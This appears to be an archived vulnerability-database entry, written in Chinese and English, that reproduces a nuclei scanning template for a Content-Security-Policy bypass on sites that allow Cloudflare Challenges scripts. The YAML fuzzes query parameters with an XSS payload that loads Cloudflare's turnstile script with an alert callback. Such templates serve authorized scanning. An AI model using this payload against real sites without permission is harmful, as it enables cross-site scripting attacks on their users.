---
title: 'cloudflare-challenges-csp-bypass: Content-Security-Policy Bypass - Cloudflare Challenges'
cve: ''
severity: 中危
type: ''
vendor: ''
product: cloudflare challenges
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudflare-challenges-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/gyRe0t8xfB2XHSnf8Zm9p5cwOgFWtAHsRdy1pO_JUyUbijCRGigCuFe9tAwt_9i1F_7cSa6rhNmfV2G4swTthNT7KbnRQzyVNRdG46bZkLHl4e9YYKUqvDxh2lmZipQ
references:
- https://s4e.io/tools/cloudflare-challenges-content-security-policy-bypass-scanner
- https://developers.cloudflare.com/fundamentals/reference/policies-compliances/content-security-policies/
- https://community.cloudflare.com/t/bypass-content-security-policy-for-a-specific-url/769448
- https://developers.cloudflare.com/cloudflare-challenges/challenge-types/javascript-detections/
- https://community.cloudflare.com/t/csp-in-challenge-page-html-blocking-redirects-to-cloudflare-one-login/922275
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# cloudflare-challenges-csp-bypass: Content-Security-Policy Bypass - Cloudflare Challenges

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gyRe0t8xfB2XHSnf8Zm9p5cwOgFWtAHsRdy1pO_JUyUbijCRGigCuFe9tAwt_9i1F_7cSa6rhNmfV2G4swTthNT7KbnRQzyVNRdG46bZkLHl4e9YYKUqvDxh2lmZipQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：cloudflare challenges
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: cloudflare-challenges-csp-bypass

info:
  name: Content-Security-Policy Bypass - Cloudflare Challenges
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,cloudflare-challenges,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "cloudflare.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: cloudflare_challenges_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://challenges.cloudflare.com/turnstile/v0/api.js?onload=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "cloudflare_challenges_csp_xss == true"
# digest: 4a0a00473045022100f6249c504277573338615432c7136b9cd425e2b05eb3772abcfb8122e9044a0f02205ac2a962f8ee3fe702d5c39b2473c20ba025f73a61ec54beb748d5b07ed60c72:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cloudflare-challenges-csp-bypass-content-security-policy-bypass-cloudflare-challenges.yaml`](../../pocs/2025/2025_cloudflare-challenges-csp-bypass-content-security-policy-bypass-cloudflare-challenges.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudflare-challenges-csp-bypass.yaml
- https://s4e.io/tools/cloudflare-challenges-content-security-policy-bypass-scanner
- https://developers.cloudflare.com/fundamentals/reference/policies-compliances/content-security-policies/
- https://community.cloudflare.com/t/bypass-content-security-policy-for-a-specific-url/769448
- https://developers.cloudflare.com/cloudflare-challenges/challenge-types/javascript-detections/
- https://community.cloudflare.com/t/csp-in-challenge-page-html-blocking-redirects-to-cloudflare-one-login/922275
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
